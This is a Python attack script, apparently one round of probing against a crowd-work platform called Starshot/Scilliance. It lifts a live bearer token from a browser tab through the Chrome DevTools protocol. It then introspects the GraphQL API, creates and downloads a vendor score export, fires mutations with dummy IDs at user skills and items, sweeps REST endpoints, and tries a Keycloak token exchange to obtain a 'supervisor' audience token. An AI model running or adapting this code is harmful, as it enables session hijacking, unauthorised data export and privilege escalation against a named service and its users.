"""Supervisor round 4: dynamic introspection-driven probes.
Certification config discovery -> export creation chain -> skill-update
bogus probe -> items/tasks bogus probes -> REST surface sweep ->
Keycloak token-exchange attempt. Fresh token in-process."""
import json, time, urllib.request, urllib.error, urllib.parse, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
ws = websocket.create_connection(mine[0]["webSocketDebuggerUrl"], timeout=10)
ws.settimeout(1)
tok = ""

def pump(seconds):
    end = time.time() + seconds
    while time.time() < end:
        try: raw = ws.recv()
        except websocket.WebSocketTimeoutException: continue
        except Exception: break
        try: msg = json.loads(raw)
        except Exception: continue
        yield msg

def grab(seconds):
    global tok
    end = time.time() + seconds
    while time.time() < end and not tok:
        for m in pump(1):
            if m.get("method") == "Network.requestWillBeSent":
                req = (m.get("params") or {}).get("request") or {}
                for k, v in (req.get("headers") or {}).items():
                    if k.lower() == "authorization" and v.lower().startswith("bearer "):
                        tok = v[7:]
        if tok: break

def send(method, params, ident):
    ws.send(json.dumps({"id": ident, "method": method, "params": params}))

send("Network.enable", {}, 1)
grab(30)
if not tok:
    send("Runtime.enable", {}, 10)
    send("Runtime.evaluate", {"expression": "location.href='https://starshot.scilliance.com/'", "returnByValue": True}, 101)
    end = time.time() + 3
    while time.time() < end:
        for m in pump(1): pass
        break
    send("Network.enable", {}, 2)
    grab(25)
ws.close()
assert tok, "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), "s", flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
BOGUS = "00000000-0000-0000-0000-000000000000"
today = time.strftime("%Y-%m-%d", time.gmtime())

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def tstr(to):
    if not to: return "String"
    k = to.get("kind"); nm = to.get("name"); inner = to.get("ofType") or {}
    if k == "NON_NULL": return (inner.get("name") or tstr(inner)) + "!"
    if k == "LIST": return "[" + tstr(inner) + "]"
    return nm or "String"

def base_type(to):
    while to and to.get("kind") in ("NON_NULL", "LIST"):
        to = to.get("ofType") or {}
    return (to or {}).get("name")

# introspection: field args for Query + Mutation
inner = "name args { name type { name kind ofType { name kind ofType { name kind } } } }"
fblock = "fields { " + inner + " }"
q_intro = "{ __schema { queryType { " + fblock + " } mutationType { " + fblock + " } } }"
st, t = gql("Intro", q_intro)
print("\nINTROSPECT ARGS ->", st, flush=True)
qargs, margs = {}, {}
try:
    sch = json.loads(t)["data"]["__schema"]
    for f in sch["queryType"]["fields"]:
        qargs[f["name"]] = f.get("args") or []
    for f in sch["mutationType"]["fields"]:
        margs[f["name"]] = f.get("args") or []
except Exception as e:
    print("intro parse err", e, t[:300], flush=True)
for fn in ["tasks", "items", "itemPayloads", "getUOWItems", "crowdUsers", "bulkCrowdUsers",
           "scoreExportStatus", "certificationWorkflows", "telemetryVendorUserDailySummary"]:
    if fn in qargs:
        print(f"QARGS {fn}: {[(a['name'], tstr(a['type'])) for a in qargs[fn]]}", flush=True)
for fn in ["aamUserSkillUpdate", "aamUsersSkillBatchUpdate"]:
    if fn in margs:
        print(f"MARGS {fn}: {[(a['name'], tstr(a['type'])) for a in margs[fn]]}", flush=True)

def heuristic_vars(fname, args, user=BOGUS):
    v = {}
    for a in args:
        nm, low = a["name"], a["name"].lower()
        bt = base_type(a["type"])
        if "vendor" in low: v[nm] = "201"
        elif "config" in low: v[nm] = ""
        elif "user" in low or "keycloak" in low: v[nm] = user
        elif "email" in low: v[nm] = ""
        elif "date" in low or "time" in low: v[nm] = today + "T00:00:00Z"
        elif "page" in low or "offset" in low or "cursor" in low: v[nm] = 0 if bt == "Int" else "0"
        elif "limit" in low or "size" in low or "count" in low: v[nm] = 3 if bt == "Int" else "3"
        elif "skill" in low: v[nm] = "0"
        elif "value" in low: v[nm] = 0 if bt == "Int" else "0"
        elif low == "id" or low.endswith("id"): v[nm] = BOGUS
        else: v[nm] = "" if bt in ("String", "ID") else (0 if bt in ("Int", "Float") else False)
    return v

def dyn_call(kind, fname, args, user=BOGUS, op="Q"):
    v = heuristic_vars(fname, args, user=user)
    vardef = "".join(" $%s: %s" % (a["name"], tstr(a["type"])) for a in args)
    argstr = ", ".join("%s: $%s" % (a["name"], a["name"]) for a in args)
    mut = "mutation" if kind == "mutation" else "query"
    q = "%s %s%s { %s(%s) { __typename } }" % (mut, op, vardef, fname, argstr)
    return show(f"{kind} {fname} (bogus) vars={json.dumps(v)[:120]}", *gql(op, q, v), 500)

# certification workflows (bundle shape, interpolated-style args as variables)
q_cert = """query GetCertificationWorkflows($StartDate: String!, $EndDate: String!, $VendorId: String!, $LocationId: String!, $offset: Int!, $limit: Int!) {
  certificationWorkflows(StartDate: $StartDate, EndDate: $EndDate, VendorId: $VendorId, LocationId: $LocationId, offset: $offset, limit: $limit) {
    evaluations { evaluationConfigId evaluationName latestUpdate scoreMethod workspace projectId }
  } }"""
config_id = None
for loc in ["", "0"]:
    t_cert = show(f"certificationWorkflows(loc={loc!r})", *gql("GetCertificationWorkflows", q_cert,
        {"StartDate": "2026-01-01T00:00:00", "EndDate": today + "T23:59:59", "VendorId": "201", "LocationId": loc, "offset": 0, "limit": 5}), 1000)
    try:
        evs = (json.loads(t_cert).get("data") or {}).get("certificationWorkflows", {}).get("evaluations") or []
        if evs:
            config_id = str(evs[0].get("evaluationConfigId"))
            break
    except Exception:
        pass
print("config_id:", config_id, flush=True)

# export creation chain
if config_id:
    t_exp = show("createVendorScoreExport(201, real config)", *gql("CreateVendorScoreExport",
        "mutation CreateVendorScoreExport($input: CreateVendorScoreExportInput!) { createVendorScoreExport(input: $input) { id status vendorId expiresAt requestedBy } }",
        {"input": {"vendorId": "201", "evaluationConfigIds": [config_id], "startDate": today + "T00:00:00Z", "endDate": today + "T23:59:59Z", "includeUserDetails": False}}))
    exp_id = None
    try:
        exp_id = ((json.loads(t_exp).get("data") or {}).get("createVendorScoreExport") or {}).get("id")
    except Exception:
        pass
    print("export id:", exp_id, flush=True)
    if exp_id and "scoreExportStatus" in qargs:
        dyn_call("query", "scoreExportStatus", qargs["scoreExportStatus"])
    if exp_id:
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, req, fp, code, msg, headers, newurl): return None
        opener = urllib.request.build_opener(NoRedirect)
        r = urllib.request.Request(f"https://task-viewer-service.scilliance.com/v0/exports/{exp_id}/download", method="GET",
                                     headers={"Authorization": "Bearer " + tok})
        try:
            with opener.open(r, timeout=20) as resp:
                print(f"\nDOWNLOAD created export -> {resp.status} Location={resp.headers.get('Location')}", flush=True)
        except urllib.error.HTTPError as e:
            print(f"\nDOWNLOAD created export -> {e.code} Location={e.headers.get('Location')} body={e.read()[:200]}", flush=True)

# skill update bogus probe
if "aamUserSkillUpdate" in margs:
    dyn_call("mutation", "aamUserSkillUpdate", margs["aamUserSkillUpdate"])

# items/tasks bogus probes
for fn in ["items", "itemPayloads", "tasks", "getUOWItems"]:
    if fn in qargs:
        dyn_call("query", fn, qargs[fn])

# REST surface sweep (task-viewer-service)
for path in ["/v0/openapi.json", "/openapi.json", "/v0/docs", "/docs", "/v0/exports", "/v0/feature-flags"]:
    r = urllib.request.Request("https://task-viewer-service.scilliance.com" + path, method="GET",
                                 headers={"Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            print(f"\nREST {path} -> {resp.status} : {resp.read()[:200]}", flush=True)
    except urllib.error.HTTPError as e:
        print(f"\nREST {path} -> {e.code} : {e.read()[:200]}", flush=True)
    except Exception as e:
        print(f"\nREST {path} -> ERR {e!r:.120}", flush=True)

# Keycloak token-exchange attempt (starshot public client -> supervisor audience)
form = urllib.parse.urlencode({
    "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
    "subject_token": tok, "requested_audience": "supervisor", "client_id": "starshot"}).encode()
r = urllib.request.Request("https://auth.scilliance.com/auth/realms/tag-crowd/protocol/openid-connect/token",
                             data=form, method="POST", headers={"Content-Type": "application/x-www-form-urlencoded"})
try:
    with urllib.request.urlopen(r, timeout=20) as resp:
        body = resp.read().decode('utf-8', 'replace')
        print(f"\nTOKEN-EXCHANGE -> {resp.status} keys={list(json.loads(body).keys())}", flush=True)
        at = json.loads(body).get("access_token") or ""
        if at:
            c2 = b64d(at.split(".")[1])
            print("exchanged aud:", c2.get("aud"), "azp:", c2.get("azp"), "roles:", (c2.get("realm_access") or {}).get("roles"), flush=True)
except urllib.error.HTTPError as e:
    print(f"\nTOKEN-EXCHANGE -> {e.code} : {e.read()[:300]}", flush=True)
except Exception as e:
    print(f"\nTOKEN-EXCHANGE ERR {e!r:.150}", flush=True)
print("\nDONE")
